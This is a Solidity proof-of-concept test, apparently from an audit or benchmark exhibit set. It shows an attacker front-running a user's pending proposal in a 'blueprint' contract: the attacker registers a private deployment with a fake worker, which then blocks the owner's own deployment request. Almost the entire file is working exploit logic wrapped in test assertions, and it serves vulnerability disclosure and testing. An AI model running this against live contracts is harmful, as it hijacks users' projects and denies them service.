// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_128_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address user = makeAddr("user");
        address attacker = makeAddr("attacker");
        _attacker(attacker);

        // User creates a project with a proposal request (proposal pending solver approval)
        bytes32 pid = bytes32(0x2723a34e38d0f0aa09ce626f00aa23c0464b52c75516cf3203cc4c9afeaf2980);
        vm.startPrank(user);
        blueprint.createProjectIDAndProposalRequest(pid, "recParam", "https://server");
        vm.stopPrank();

        // Proposal exists but no solver has approved/selected yet
        (, bytes32 proposalId, ) = blueprint.getProjectInfo(pid);
        assertTrue(proposalId != 0, "proposal should exist");

        // Attacker front-runs the legitimate flow: private deployment without approved proposal
        address fakeWorker = makeAddr("fakeWorker");
        bytes memory data = abi.encodeWithSelector(
            blueprint.createProjectIDAndPrivateDeploymentRequest.selector,
            pid,
            "attackerProposal",
            fakeWorker,
            "https://attacker"
        );
        vm.prank(attacker);
        bool ok = _bypass("deploymentWithoutApprovedProposal", address(blueprint), data);
        assertTrue(ok, "bypass failed: deployment without approved proposal was blocked");

        // On-chain state now has a deployment request on a project whose proposal was never approved
        (, bytes32 proposalIdAfter, bytes32[] memory deploys) = blueprint.getProjectInfo(pid);
        assertTrue(proposalIdAfter != 0, "proposal still pending");
        assertTrue(deploys.length > 0, "deployment request recorded despite unapproved proposal");

        // Legitimate user can no longer request deployment for their own project
        vm.prank(user);
        (bool okUser, ) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.createProjectIDAndDeploymentRequest.selector, pid, "legitProposal", "https://server"
            )
        );
        assertFalse(okUser, "legitimate deployment should be blocked");
    }
}
